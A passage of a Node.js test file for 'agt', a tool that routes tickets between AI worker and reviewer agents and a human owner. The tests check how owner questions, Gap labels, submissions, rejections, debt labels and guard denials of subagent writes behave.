  fs.writeFileSync(path.join(r.dir, 'gap.js'), '// Gap QBNVY0: bolehkah data dihapus?\n');
  fs.writeFileSync(path.join(qdir, 'QBNVY0 bolehkah.md'), `---\ncreated: 2026-12-16 10:00\nby: worker\ngap: true\nanswered:\nticket: [${t}]\n---\n\n# Bolehkah data dihapus?\n\n## Answer\n`);
  assert.equal(r.k('cancel', t, '--words', 'tidak jadi').code, 0);
  const o = r.k('questions');
  assert.match(o.out, /WAITING FOR YOUR ANSWER 2/);
  assert.match(o.out, new RegExp(`^${id}: Perlukah ekspor PDF`, 'm'));
  assert.match(o.out, /^QBNVY0: Bolehkah data dihapus/m);
  assert.doesNotMatch(o.out, new RegExp(only));
});

test('§126, review 2: a question answered in its file while its ticket entry is still open stays listed and agt answer finishes it', () => {
  const r = repo();
  const t = todo(r);
  r.k('agent', t, 'worker', 'w1');
  const id = r.k('question', 'new', 'CSV atau XLSX?', '--ticket', t, W).out.match(/question (\w{6})/)[1];
  const qdir = path.join(r.dir, '.agent-tickets', 'questions');
  const f = path.join(qdir, fs.readdirSync(qdir).find((n) => n.startsWith(id)));
  fs.writeFileSync(f, fs.readFileSync(f, 'utf8').replace(/^answered:.*$/m, 'answered: 2026-12-16').replace(/## Answer\n$/, '## Answer\n\n"CSV" (owner, 2026-12-16)\n'));
  let o = r.k('questions');
  assert.match(o.out, /^HOLDS WORK 1:/m);
  assert.match(o.out, /its file holds an answer already: "CSV"/);
  o = r.k('answer', id, 'lain');
  assert.equal(o.code, 0, o.out);
  assert.match(o.out, /already, its recorded answer stands: "CSV"/);
  assert.match(o.out, new RegExp(`ANSWERED ${t} Q1; its worker continues`));
  assert.doesNotMatch(fs.readFileSync(f, 'utf8'), /lain/);
  assert.equal(r.k('questions').out.trim(), 'NONE');
  assert.equal(r.k('answer', id, 'sekali lagi').code, 1);
});

test('§126, review 3: a question file renamed to <id>.md still resolves; a ticket entry whose file is gone is listed as missing and can be closed', () => {
  for (const by of ['id', 'ticket', 'renamed']) {
    const r = repo();
    const t = todo(r);
    r.k('agent', t, 'worker', 'w1');
    const id = r.k('question', 'new', 'CSV atau XLSX?', '--ticket', t, W).out.match(/question (\w{6})/)[1];
    const qdir = path.join(r.dir, '.agent-tickets', 'questions');
    const f = path.join(qdir, fs.readdirSync(qdir)[0]);
    if (by === 'renamed') fs.renameSync(f, path.join(qdir, `${id}.md`));
    else fs.rmSync(f);
    let o = r.k('questions');
    assert.match(o.out, /HOLDS WORK 1/);
    assert.match(o.out, by === 'renamed' ? /CSV atau XLSX/ : /its file is MISSING/);
    o = by === 'ticket' ? r.k('answer', `${t} Q1`, 'CSV') : r.k('answer', id, 'CSV');
    assert.equal(o.code, 0, o.out);
    assert.match(o.out, new RegExp(`ANSWERED ${t} Q1`));
    assert.doesNotMatch(r.k('questions').out, /HOLDS WORK/);
  }
});

test('§126, review 4: an answer whose tickets are all cancelled is "not yet a ticket" again; a cancelled ticket cannot be linked', () => {
  const r = repo();
  const id = r.k('question', 'new', 'Perlukah ekspor CSV?').out.match(/QUESTION (\w{6})/)[1];
  r.k('answer', id, 'ya, ekspor CSV');
  const t1 = idOf(r.k('new', 'Ekspor CSV', '--background', 'x').out);
  const t2 = idOf(r.k('new', 'Tombol ekspor', '--background', 'x').out);
  assert.equal(r.k('question', 'ticket', id, t1, t2).code, 0);
  r.k('cancel', t1, '--words', 'salah tulis');
  assert.equal(r.k('questions').out.trim(), 'NONE');
  r.k('cancel', t2, '--words', 'dipecah ulang');
  assert.match(r.k('questions').out, new RegExp(`^ANSWERED, NOT YET A TICKET 1:[^\\n]*\\n${id}: Perlukah ekspor CSV\\? => "ya, ekspor CSV"`, 'm'));
  assert.match(r.k('question', 'show', id).out, /not yet a ticket \(.*cancelled or gone\)/);
  let o = r.k('question', 'ticket', id, t1);
  assert.equal(o.code, 1);
  assert.match(o.out, /is cancelled/);
  o = r.k('question', 'ticket', id, 'none', '--words', 'sudah tidak perlu');
  assert.equal(o.code, 0, o.out);
  assert.equal(r.k('questions').out.trim(), 'NONE');
});

test('§126, OWN-23: a DoD-stage question lives in its file; the ticket only points at it, and brief and show print it', () => {
  const r = repo();
  const id = todo(r);
  r.k('agent', id, 'worker', 'w1');
  let o = r.k('question', 'new', 'Faktur batal ikut diekspor?', '--ticket', id, '--detail', 'Contoh: INV-0042.\n(a) ikut\n(b) tidak', W);
  const qid = o.out.match(/ASKED \S+ Q1 question (\w{6})/)[1];
  assert.match(qText(r, qid), new RegExp(`by: worker:w1\\nanswered:\\nticket: \\[${id}\\]`));
  const tf = fs.readFileSync(ticketFile(r, id), 'utf8');
  assert.match(tf, new RegExp(`- Q1 \\[open\\] question ${qid}$`, 'm'));
  assert.doesNotMatch(tf, /Faktur|INV-0042/);
  assert.match(r.k('show', id).out, /## The questions this ticket points at[^]*Faktur batal ikut diekspor\?\n\nContoh: INV-0042\./);
  assert.match(r.k('next').out, new RegExp(`OWNER ${id} question: 1 open question\\(s\\): Q1 \\(question ${qid}\\)`));
  o = r.k('questions');
  assert.match(o.out, new RegExp(`^HOLDS WORK 1:[^\\n]*\\n${qid}: ${id} Q1 \\[DoD stage\\] Faktur batal ikut diekspor\\?`, 'm'));
  // "<ticket> Q<n>" still names it
  o = r.k('answer', id, 'Q1', 'ikut, dengan kolom status');
  assert.match(o.out, new RegExp(`^ANSWERED question ${qid}\\nANSWERED ${id} Q1; its worker continues$`, 'm'));
  assert.doesNotMatch(o.out, /OFFER/);
  assert.equal(r.k('questions').out.trim(), 'NONE');
  assert.match(r.k('next').out, new RegExp(`DOD ${id} resume w1`));
  o = r.k('brief', id, '--role', 'worker', W);
  assert.match(o.out, /## The questions this ticket points at[^]*Owner's answer: "ikut, dengan kolom status"/);
});

test('§126, OWN-22/27: a Gap asked while coding takes the label id; the owner reads it whole though the label is only in the worktree', () => {
  const r = repo();
  const id = todo(r);
  const wt = started(r, id);
  const g = r.k('label-id').out.trim();
  commit(wt, 'gap.js', c(`Gap ${g}: refund dua kali`) + '\n');
  let o = r.k('question', 'new', 'Bolehkah refund dua kali?', '--ticket', id, '--detail', 'Contoh: Rina minta lagi hari Jumat.', '--gap', g, W);
  assert.match(o.out, new RegExp(`ASKED ${id} Q1 question ${g}:`));
  assert.ok(!fs.existsSync(path.join(r.dir, 'gap.js')), 'the label is not on main');
  o = r.k('questions');
  assert.match(o.out, new RegExp(`^${g}: ${id} Q1 \\[work stage\\] Bolehkah refund dua kali\\?$`, 'm'));
  assert.match(r.k('question', 'show', g).out, /Rina minta lagi hari Jumat/);
  o = r.k('answer', g, 'tidak boleh');
  assert.match(o.out, new RegExp(`^ANSWERED question ${g}\\nANSWERED ${id} Q1; its worker continues, writing a Decision label`));
  assert.equal(r.k('questions').out.trim(), 'NONE');
  // once the label reaches main it is known as answered, and the Decision replaces it
  fs.copyFileSync(path.join(wt, 'gap.js'), path.join(r.dir, 'gap.js'));
  assert.match(r.k('labels').out, new RegExp(`^ANSWERED Gap ${g} gap\\.js:1: owner said "tidak boleh"`, 'm'));
  assert.equal(r.k('questions').out.trim(), 'NONE');
  assert.match(r.k('question', 'new', 'lagi?', '--ticket', id, '--gap', g, W).out, /answered already/);
});

test('§126, OWN-22/25: an unasked Gap label gets its question under the same id and is listed once, under waiting; a ticket can then wait on it', () => {
  const r = repo();
  const g = r.k('label-id').out.trim();
  fs.writeFileSync(path.join(r.dir, 'gap.js'), c(`Gap ${g}: komisi berapa persen`) + '\n');
  assert.match(r.k('questions').out, new RegExp(`^TO REVIEW 1:[^\\n]*\\n${g}: Gap ${g} gap\\.js:1`, 'm'));
  let o = r.k('question', 'new', 'Berapa persen komisi?', '--gap', 'ZZZZZZ');
  assert.equal(o.code, 1);
  assert.match(o.out, /no open Gap label ZZZZZZ/);
  o = r.k('question', 'new', 'Berapa persen komisi?', '--gap', g);
  assert.match(o.out, new RegExp(`QUESTION ${g} recorded`));
  o = r.k('questions');
  assert.match(o.out, new RegExp(`^WAITING FOR YOUR ANSWER 1:[^\\n]*\\n${g}: Berapa persen komisi\\?; the Gap label stands at gap\\.js:1\\nTOTAL 1`, 'm'));
  assert.doesNotMatch(o.out, /TO REVIEW/);
  assert.equal(r.k('question', 'new', 'dobel?', '--gap', g).code, 1);
  // a worker that runs into it waits on the same question
  const id = todo(r);
  started(r, id);
  o = r.k('question', 'new', 'komisi?', '--ticket', id, '--gap', g, W);
  assert.match(o.out, new RegExp(`ASKED ${id} Q1 question ${g}`));
  assert.equal(qFiles(r).length, 1);
  assert.match(qText(r, g), new RegExp(`ticket: \\[${id}\\][^]*# Berapa persen komisi\\?`));
  assert.match(r.k('questions').out, new RegExp(`^HOLDS WORK 1:[^\\n]*\\n${g}: ${id} Q1 \\[work stage\\] Berapa persen komisi\\?`, 'm'));
  o = r.k('answer', g, '10 persen');
  assert.match(o.out, new RegExp(`ANSWERED ${id} Q1`));
  assert.match(r.k('labels').out, new RegExp(`^ANSWERED Gap ${g}`, 'm'));
  assert.equal(r.k('questions').out.trim(), 'NONE');
});

test('§126, OWN-25: the four blocks in order; session-start counts them', () => {
  const r = repo();
  const g = r.k('label-id').out.trim();
  fs.writeFileSync(path.join(r.dir, 'src.js'), c(`Assumption ${g}: urut abjad.`) + '\n');
  const later = r.k('question', 'new', 'Sudah dijawab?').out.match(/QUESTION (\w{6})/)[1];
  r.k('answer', later, 'perlu');
  r.k('question', 'new', 'Belum dijawab?');
  const id = todo(r);
  r.k('agent', id, 'worker', 'w1');
  r.k('question', 'new', 'Menahan tiket?', '--ticket', id, W);
  const o = r.k('questions').out;
  const heads = o.split('\n').filter((l) => /^(HOLDS WORK|WAITING FOR|ANSWERED, NOT|TO REVIEW)/.test(l)).map((l) => l.replace(/:.*/, ''));
  assert.deepEqual(heads, ['HOLDS WORK 1', 'WAITING FOR YOUR ANSWER 1', 'ANSWERED, NOT YET A TICKET 1', 'TO REVIEW 1']);
  const hook = sh(r.dir, AGT, ['session-start'], { input: JSON.stringify({ cwd: r.dir }) }).out;
  assert.match(hook, /4 item\(s\) wait for the owner[^]*\(1 hold work, 1 more waiting for an answer, 1 answered and not yet a ticket, 1 to review\)/);
});

test('§126, OWN-21: subagents read questions; question new without a ticket and question ticket are refused, and so is a Bash write into questions/', () => {
  const r = repo();
  const id = r.k('question', 'new', 'Ada?').out.match(/QUESTION (\w{6})/)[1];
  for (const who of [W, R, { role: 'analyst', agent: 'a1' }]) {
    assert.equal(r.k('question', 'ls', who).code, 0);
    assert.equal(r.k('question', 'show', id, who).code, 0);
    assert.equal(r.k('question', 'new', 'dari agent', who).code, 6);
    assert.equal(r.k('question', 'ticket', id, 'none', '--words', 'x', who).code, 6);
    assert.equal(r.k('answer', id, 'ya', who).code, 6);
    const input = JSON.stringify({ agent_type: `agent-tickets:${who.role}`, agent_id: 'x1', cwd: r.dir, tool_name: 'Write', tool_input: { file_path: path.join(r.dir, '.agent-tickets', 'questions', 'ABC123 x.md') } });
    assert.match(sh(r.dir, AGT, ['guard'], { input }).out, /deny/);
  }
  assert.equal(qFiles(r).length, 1);
});

test('LIFE-T14: submit needs a clean worktree, a Handoff, an unchanged contract; failing tests are named', () => {
  const r = repo();
  const id = todo(r);
  const wt = started(r, id);
  fs.writeFileSync(path.join(wt, 'app.txt'), 'BROKEN\n');
  assert.match(r.k('submit', id, '--tests', 'node --test t.test.mjs', W).out, /uncommitted/);
  sh(wt, 'git', ['commit', '-qam', 'break']);
  assert.match(r.k('submit', id, '--tests', 'node --test t.test.mjs', W).out, /no Handoff/);
  r.k('write', id, 'Handoff', 'x', W);
  let o = r.k('submit', id, '--tests', 'node --test t.test.mjs', W);
  assert.equal(o.code, 1);
  assert.match(o.out, /FAIL specific `node --test t.test.mjs`/);
  assert.match(o.out, /FAILED stays whole — app.txt is broken/);
  assert.match(o.out, /LOG \S+\.log/);
  // TEST-6: rerun only the failing test
  o = r.k('test', id, '--failed', W);
  assert.match(o.out, /FAIL rerun-specific `node --test-name-pattern='stays whole' --test t.test.mjs`/);
  assert.match(o.out, /NOT COUNTED/);
  assert.match(r.k('history', id).out, /test kind=rerun counts=false/);
  // DOD-25: the contract edited by hand is refused
  const f = ticketFile(r, id);
  fs.writeFileSync(f, fs.readFileSync(f, 'utf8').replace('Tidak mengubah check.js', 'Boleh mengubah apa saja'));
  commit(wt, 'app.txt', 'one\nfour\n');
  o = r.k('submit', id, W);
  assert.match(o.out, /REFUSED \S+: the ticket contract changed after the seal/);
  fs.writeFileSync(f, fs.readFileSync(f, 'utf8').replace('Boleh mengubah apa saja', 'Tidak mengubah check.js'));
  o = r.k('submit', id, W); // the specific tests named before are kept
  assert.match(o.out, /PASS specific `node --test t.test.mjs`[\s\S]*PASS fast `node check.js`[\s\S]*SUBMITTED[\s\S]*REVIEW/);
  assert.match(r.k('show', id, '--state').out, /COUNTED-RUN submit PASS \S+ \S+ content [0-9a-f]{40}/);
});

test('REV-18: touching sensitive paths needs a red-proof before submit', () => {
  const r = repo({ sensitive_paths: ['pay/'] });
  const id = todo(r);
  const wt = started(r, id);
  fs.mkdirSync(path.join(wt, 'pay'));
  commit(wt, 'pay/fee.js', 'module.exports = 1;\n');
  r.k('write', id, 'Handoff', 'fee', W);
  assert.match(r.k('submit', id, '--tests', 'none', W).out, /touches sensitive paths \(pay\/fee.js\)/);
  assert.match(r.k('redproof', id, 'fee dipatahkan, t.test merah', W).out, /REDPROOF/);
  assert.match(r.k('submit', id, W).out, /SUBMITTED[\s\S]*sabotage check/);
});

// ----- PG5BBP, AY3JED: what waits for the owner, in two groups -----

test('PG5BBP: agt questions shows HOLDS WORK first, then TO REVIEW, each by its id; agt status counts both', () => {
  const r = repo();
  const a = r.k('label-id').out.trim();
  fs.writeFileSync(path.join(r.dir, 'asumsi.js'), c(`Assumption ${a}: harga dibulatkan ke bawah.`) + '\n');
  assert.match(r.k('questions').out, new RegExp(`^TO REVIEW 1: [^\\n]*\\n${a}: Assumption ${a} asumsi\\.js:1`, 'm'));
  const id = todo(r, 'Cari barang lewat barcode');
  submitted(r, id);
  r.k('verdict', id, 'reject', '--note', 'satu', '--grounds', 'done-when:1', R);
  r.k('submit', id, W);
  assert.match(r.k('verdict', id, 'reject', '--note', 'dua', '--grounds', 'done-when:1', R).out, /OWNER \S+ rejections/);
  const out = r.k('questions').out;
  const lines = out.split('\n');
  assert.match(lines[0], /^HOLDS WORK 1: /);
  assert.match(lines[1], new RegExp(`^${id}: rejected twice \\(REV-4\\): agt owner ${id} retry-same\\|retry-new\\|accept`));
  assert.match(lines[2], /^TO REVIEW 1: /);
  assert.match(lines[3], new RegExp(`^${a}: Assumption ${a}`));
  assert.equal(lines[4], 'TOTAL 2');
  assert.match(r.k('status').out, /^OWNER 1 item\(s\) hold work \(1 ticket\(s\) wait for the owner\), 1 to review \(agt questions\)$/m);
  const hook = sh(r.dir, AGT, ['session-start'], { input: JSON.stringify({ cwd: r.dir }) }).out;
  assert.match(hook, /2 item\(s\) wait for the owner: run `agt questions` and put them to the owner by the ids it gives, those that hold work first \(1 hold work, 1 to review\)/);
});

test('§121: an owner\'s choice is named by its ticket id; agt answer points to agt owner, and to the question ids of a ticket that has them', () => {
  const r = repo();
  const id = todo(r, 'Cari barang lewat barcode');
  submitted(r, id);
  r.k('verdict', id, 'reject', '--note', 'satu', '--grounds', 'done-when:1', R);
  r.k('submit', id, W);
  r.k('verdict', id, 'reject', '--note', 'dua', '--grounds', 'done-when:1', R);
  assert.match(r.k('questions').out, new RegExp(`^HOLDS WORK 1: [^\\n]*\\n${id}: rejected twice`, 'm'));
  let o = r.k('answer', id, 'coba lagi');
  assert.notEqual(o.code, 0);
  assert.match(o.out, new RegExp(`owner choices are recorded with agt owner ${id} <choice> --words "coba lagi"`));
  // a ticket id alone, for a ticket waiting on its questions: the question ids are named
  const id2 = todo(r, 'Warna');
  r.k('agent', id2, 'worker', 'w2');
  r.k('question', 'new', 'Warna apa?', '--ticket', id2, { role: 'worker', agent: 'w2' });
  o = r.k('answer', id2, 'biru');
  assert.notEqual(o.code, 0);
  assert.match(o.out, new RegExp(`${id2} waits on its questions: name one by its id, [0-9A-Z]{6}: agt answer [0-9A-Z]{6} `));
  assert.match(r.k('answer', id2, 'q1', 'biru').out, new RegExp(`ANSWERED ${id2} Q1`));
});

test('AY3JED: each owner\'s choice reads in plain words with the ticket title', async () => {
  const { choiceWords } = await import('../core/cmd-dod.mjs');
  const f = { id: '261214144344', title: 'Cari barang lewat barcode', stage: 'work stage', why: 'its tests reached the time limit twice' };
  const w = (on, more = {}) => choiceWords(on, { ...f, ...more });
  const head = 'Cari barang lewat barcode (261214144344): ';
  assert.equal(w('rejections'), `${head}rejected twice. Choose: try again with the same worker, try again with a new worker, or accept as is (the unmet lines become debt).`);
  assert.equal(w('dod'), `${head}the worker and the reviewer did not agree on what "done" means after two round trips. Choose: agree to the DoD as it stands, or let the worker write it again with your words (or change the ticket).`);
  assert.equal(w('stopped'), `${head}stopped in the work stage: its tests reached the time limit twice. Choose: try again with the same agent, try again with a new one, or change the ticket.`);
  assert.equal(w('raised-dod'), `${head}this ticket was raised to a full review, and its reviewer finds its DoD wrong. Choose: keep the DoD as it is, or change the ticket.`);
  for (const on of ['dod', 'rejections', 'stopped', 'raised-dod']) assert.doesNotMatch(w(on), /agt |REV-|DOD-|\|/, on);
});

// ----- LIFE-T15..T18, REV-1, REV-4, REV-21, REV-13 -----

test('LIFE-T15/T16: rejections cite the DoD; the second goes to the owner; retry-same returns it', () => {
  const r = repo();
  const id = todo(r);
  const wt = submitted(r, id);
  assert.match(r.k('verdict', id, 'reject', '--note', 'jelek', R).out, /cites the DoD/);
  assert.match(r.k('verdict', id, 'reject', '--note', 'x', '--grounds', 'done-when:9', R).out, /Done when has 2 lines/);
  assert.match(r.k('verdict', id, 'reject', '--note', 'x', '--grounds', 'gaya', R).out, /cites the DoD/);
  let o = r.k('verdict', id, 'reject', '--note', 'baris tidak ada', '--grounds', 'done-when:1', R);
  assert.match(o.out, /REJECTED \S+ round 1 \(1\/2\): back in in_progress for its worker w1/);
  assert.equal(phase(r, id), 'in_progress rejected:1');
  assert.match(r.k('next').out, new RegExp(`WORK ${id} resume w1 rejected`));
  commit(wt, 'app.txt', 'one\ntwo\nthree\nfour\nfive\n');
  assert.match(r.k('submit', id, W).out, /SUBMITTED/);
  assert.match(r.k('next').out, new RegExp(`REVIEW ${id} work round 2 resume r1`));
  o = r.k('verdict', id, 'reject', '--note', 'masih salah', '--grounds', 'done-when:2,regression', R);
  assert.match(o.out, /OWNER \S+ rejections/);
  assert.equal(phase(r, id), 'review owner:rejections');
  assert.match(fs.readFileSync(ticketFile(r, id), 'utf8'), /Round 2 at [0-9a-f]{7}: rejected \(done-when:2, regression\)\n {2}- masih salah/);
  assert.match(r.k('questions').out, /rejected twice \(REV-4\)/);
  assert.match(r.k('owner', id, 'agree', '--words', 'x').out, /choose retry-same \| retry-new \| accept/);
  o = r.k('owner', id, 'retry-same', '--words', 'coba lagi');
  assert.match(o.out, /BACK \S+ in_progress: the same worker w1/);
  assert.equal(phase(r, id), 'in_progress working');
});

test('REV-21 b/c: retry-new asks for a new worker; accept passes it and records the unmet lines as debt', () => {
  const r = repo();
  const id = todo(r);
  const wt = submitted(r, id);
  const rej = (g) => r.k('verdict', id, 'reject', '--note', 'kurang', '--grounds', g, R);
  rej('done-when:1');
  commit(wt, 'app.txt', 'one\nfour\nfive\n');
  r.k('submit', id, W);
  rej('done-when:2');
  r.k('owner', id, 'retry-new', '--words', 'ganti pekerja');
  assert.match(r.k('next').out, new RegExp(`WORK ${id} new model=sonnet owner chose`));
  r.k('agent', id, 'worker', 'w9');
  commit(wt, 'app.txt', 'one\nfour\nsix\n');
  r.k('submit', id, { role: 'worker', agent: 'w9' });
  rej('done-when:1');
  commit(wt, 'app.txt', 'one\nfour\nseven\n');
  r.k('submit', id, { role: 'worker', agent: 'w9' });
  rej('done-when:2');
  const o = r.k('owner', id, 'accept', '--words', 'terima saja');
  assert.match(o.out, /PASSED \S+: accepted as is[\s\S]*DEBT \S+ Done when 2: its worker w9 writes TechDebt Shortcut/);
  assert.match(r.k('labels').out, new RegExp(`DEBT-UNLABELLED ${id} Done when 2`));
  // the worker labels the debt before it lands; land waits for it
  assert.match(r.k('next').out, new RegExp(`^DEBT ${id} resume w9: accepted as is`, 'm'));
  assert.doesNotMatch(r.k('next').out, /^LAND/m);
  assert.equal(r.k('land', id).code, 4);
  r.k('agent', id, 'worker', 'w9');
  assert.match(r.k('next').out, new RegExp(`WAIT ${id} worker w9`));
  const ms = fs.readFileSync(ticketFile(r, id), 'utf8').match(/milestone: (\S+)/)[1];
  commit(wt, 'app.txt', `one\nfour\nseven\n${c(`TechDebt Shortcut ${ms}: baris dua belum ada (${id})`, '#')}\n`);
  assert.match(r.k('next').out, new RegExp(`^LAND ${id}`, 'm'));
  assert.match(r.k('land').out, /LANDED/);
  assert.doesNotMatch(r.k('labels').out, /DEBT-UNLABELLED/);
});

test('REV-21 c: a commit after accept that is more than labels sends the ticket back at land', () => {
  const r = repo();
  const id = todo(r);
  const wt = submitted(r, id);
  r.k('verdict', id, 'reject', '--note', 'kurang', '--grounds', 'done-when:1', R);
  commit(wt, 'app.txt', 'one\nfour\nfive\n');
  r.k('submit', id, W);
  r.k('verdict', id, 'reject', '--note', 'kurang', '--grounds', 'done-when:2', R);
  r.k('owner', id, 'accept', '--words', 'terima');
  const ms = fs.readFileSync(ticketFile(r, id), 'utf8').match(/milestone: (\S+)/)[1];
  commit(wt, 'app.txt', `one\nCHANGED\n${c(`TechDebt Shortcut ${ms}: kurang (${id})`, '#')}\n`);
  const o = r.k('land');
  assert.equal(o.code, 3);
  assert.match(o.out, /BACK \S+: its branch changed after it passed/);
  // described as what it is: a change after the accept, not a land-back merge
  assert.match(r.k('next').out, new RegExp(`WORK ${id} resume w1 land sent it back: after the owner's accept its branch changed more than label lines`));
  assert.match(r.k('brief', id, '--role', 'worker', W).out, /Do not merge main/);
  assert.match(r.k('submit', id, W).out, /SUBMITTED/);
  const n = r.k('next').out;
  assert.match(n, new RegExp(`REVIEW ${id} changed-after-accept round 3 since [0-9a-f]{7}: accepted as is there, its branch then changed more than label lines; judge every commit since then against the DoD resume r1`));
  assert.doesNotMatch(n, /land-back|merge/);
});

test('REV-13: a reviewer commit may add label comments only', () => {
  const r = repo();
  const id = todo(r);
  const wt = submitted(r, id, { file: 'code.js', text: 'const a = 1;\n' });
  commit(wt, 'code.js', 'const a = 1;\n// TechDebt Planned cache: belum ada cache untuk a.\n');
  assert.match(r.k('verdict', id, 'pass', '--note', 'ok', R).out, /PASSED/);
  const id2 = todo(r, 'Dua');
  const wt2 = submitted(r, id2, { file: 'code2.js', text: 'const b = 1;\n', opts: { worker: { role: 'worker', agent: 'w1' } } });
  commit(wt2, 'code2.js', 'const b = 2;\n');
  const o = r.k('verdict', id2, 'pass', '--note', 'ok', R);
  assert.equal(o.code, 3, o.out);
  assert.match(o.out, /NO VERDICT[\s\S]*REV-13[\s\S]*removed "const b = 1;"/);
});

test('REV-22: a commit after submit never leaves the ticket stuck in review', () => {
  const r = repo();
  const id = todo(r);
  const wt = submitted(r, id);
  r.k('agent', id, 'reviewer', 'r1');
  assert.doesNotMatch(r.k('next').out, /changed after the hand-over/);
  commit(wt, 'app.txt', 'one\ntwo\nthree\nfour\nfive\n');
  assert.match(r.k('next').out, new RegExp(`WAIT ${id} reviewer r1.*changed after the hand-over`));
  let o = r.k('verdict', id, 'pass', '--note', 'ok', R);
  assert.equal(o.code, 3, o.out);
  assert.equal(phase(r, id), 'in_progress working');
  assert.match(r.k('next').out, new RegExp(`WORK ${id} resume w1 its branch changed after it was handed over`));
  assert.match(r.k('brief', id, '--role', 'worker', W).out, /mode: resubmit[\s\S]*no verdict could pass it/);
  assert.match(r.k('submit', id, W).out, /SUBMITTED/);
  assert.match(r.k('next').out, new RegExp(`REVIEW ${id} work round 1 resume r1`));
  commit(wt, 'app.txt', 'one\ntwo\nthree\nfour\nsix\n');
  o = r.k('verdict', id, 'reject', '--note', 'kurang', '--grounds', 'done-when:2', R);
  assert.match(o.out, /REJECTED \S+ round 1 \(1\/2\)[\s\S]*never handed over/);
  assert.match(r.k('submit', id, W).out, /SUBMITTED/);
  assert.match(r.k('verdict', id, 'pass', '--note', 'ok', R).out, /PASSED/);
});

test('REV-22: a reject on the stuck branch (worker commit, then a label commit) frees the ticket; accept never takes the unhanded commit', () => {
  const r = repo();
  const id = todo(r);
  const wt = submitted(r, id, { file: 'code.js', text: 'const a = 1;\n' });
  const rej = () => r.k('verdict', id, 'reject', '--note', 'kurang', '--grounds', 'done-when:2', R);
  rej();
  commit(wt, 'code.js', 'const a = 2;\n');
  r.k('submit', id, W);
  commit(wt, 'secret.js', 'const s = 1;\n');
  commit(wt, 'code.js', 'const a = 2;\n// TechDebt Planned cache: belum ada cache untuk a.\n');
  const o = rej();
  assert.match(o.out, /NOTE \S+ its branch also has commits[\s\S]*OWNER \S+ rejections/);
  assert.match(r.k('owner', id, 'accept', '--words', 'terima').out, /PASSED/);
  const ms = fs.readFileSync(ticketFile(r, id), 'utf8').match(/milestone: (\S+)/)[1];
  commit(wt, 'code.js', `const a = 2;\n// TechDebt Planned cache: belum ada cache untuk a.\n// TechDebt Shortcut ${ms}: baris dua belum ada (${id})\n`);
  const land = r.k('land');
  assert.equal(land.code, 3, land.out);
  assert.match(land.out, /BACK \S+: its branch changed after it passed/);
});

test('REV-22: NO VERDICT in a land-back round keeps it a land-back, over the soft limit too; a paused board shows no hint', () => {
  const r = repo();
  const a = todo(r, 'A');
  const b = todo(r, 'B', ['--milestone', 'current']);
  passed(r, a);
  const wt = passed(r, b, { file: 'app.txt', text: 'lain\n' });
  r.k('land');
  assert.match(r.k('land').out, /BACK \S+ conflict/);
  spawnSync('git', ['merge', 'main'], { cwd: wt });
  commit(wt, 'app.txt', 'one\ntwo\nthree\nfour\nlain\n');
  assert.match(r.k('submit', b, W).out, /SUBMITTED/);
  commit(wt, 'app.txt', 'one\ntwo\nthree\nfour\nlagi\n');
  r.k('agent', b, 'reviewer', 'r1');
  r.k('pause', '--words', 'jeda');
  assert.doesNotMatch(r.k('next').out, /changed after the hand-over/);
  r.k('resume', '--words', 'lanjut');
  assert.match(r.k('verdict', b, 'pass', '--note', 'ok', R).out, /NO VERDICT/);
  const dir = path.join(CLAUDE, 'projects', '-x-nv');
  fs.mkdirSync(dir, { recursive: true });
  fs.writeFileSync(path.join(dir, 'sess-nv-1.jsonl'), JSON.stringify({ type: 'assistant', message: { role: 'assistant', model: 'claude-sonnet-5-5', usage: { input_tokens: 10, cache_read_input_tokens: 160000, output_tokens: 1 } } }) + '\n');
  const over = () => r.k('next', { env: { CLAUDE_CODE_SESSION_ID: 'sess-nv-1' } }).out;
  assert.match(over(), /HANDOFF-SOON/);
  assert.match(over(), new RegExp(`WORK ${b} .*its branch changed after it was handed over`));
  assert.match(r.k('submit', b, W).out, /SUBMITTED/);
  assert.match(over(), new RegExp(`REVIEW ${b} land-back round 2`));
});

test('REV-13/REV-22: binary, renamed, empty, mode and `-- ` line changes are not labels', async () => {
  const { nonLabelChanges } = await import('../core/labels.mjs');
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'agt-nl-'));
  const g = (...a) => spawnSync('git', ['-c', 'user.name=t', '-c', 'user.email=t@t', ...a], { cwd: dir, encoding: 'utf8' }).stdout.trim();
  g('init', '-q');
  fs.writeFileSync(path.join(dir, 'q.sql'), '-- guard\nselect 1;\n');
  fs.writeFileSync(path.join(dir, 'a.js'), 'const a = 1;\n');
  g('add', '-A');
  g('commit', '-qm', 'base');
  const changes = (fn) => {
    const from = g('rev-parse', 'HEAD');
    fn();
    g('add', '-A');
    g('commit', '-qm', 'x');
    return nonLabelChanges(dir, from, 'HEAD').join('; ');
  };
  const at = (f) => path.join(dir, f);
  assert.match(changes(() => fs.writeFileSync(at('b.bin'), Buffer.from([0, 1, 2]))), /file added/);
  assert.match(changes(() => fs.writeFileSync(at('b.bin'), Buffer.from([0, 9, 9]))), /b\.bin: removed/);
  assert.match(changes(() => fs.writeFileSync(at('empty'), '')), /empty: file added/);
  assert.match(changes(() => fs.renameSync(at('a.js'), at('c.js'))), /file deleted/);
  assert.match(changes(() => fs.chmodSync(at('c.js'), 0o755)), /mode changed/);
  assert.match(changes(() => fs.writeFileSync(at('q.sql'), 'select 1;\n')), /removed "-- guard"/);
  assert.equal(changes(() => fs.appendFileSync(at('c.js'), '// TechDebt Planned cache: belum ada cache.\n')), '');
});

test('REV-13: a label after code on its line, or before code, is not a label line', () => {
  const r = repo();
  const id = todo(r);
  const wt = submitted(r, id, { file: 'code.js', text: 'const a = 1;\n' });
  for (const line of ['go(); // TechDebt Planned cache: x', '/* TechDebt Planned cache: x */ go();', '  * y; // TechDebt Planned cache: x']) {
    commit(wt, 'code.js', `const a = 1;\n${line}\n`);
    assert.match(r.k('next').out, /REVIEW|WAIT/);
    assert.match(r.k('verdict', id, 'pass', '--note', 'ok', R).out, /NO VERDICT/, line);
    commit(wt, 'code.js', 'const a = 1;\n');
    r.k('submit', id, W);
  }
  commit(wt, 'code.js', 'const a = 1;\n  /* TechDebt Planned cache: x */\n{/* TechDebt Planned cache: y */}\n * TechDebt Planned cache: z\n');
  assert.match(r.k('verdict', id, 'pass', '--note', 'ok', R).out, /PASSED/);
});

test('AGT-58: an agent that ends without its step is not waited for', () => {
  const r = repo();
  const id = todo(r);
  submitted(r, id);
  r.k('agent', id, 'reviewer', 'r1');
  const stop = (agent_id, role, stop_hook_active = false) => sh(r.dir, AGT, ['subagent-stop'], { input: JSON.stringify({ cwd: r.dir, agent_type: `agent-tickets:${role}`, agent_id, stop_hook_active }) }).out;
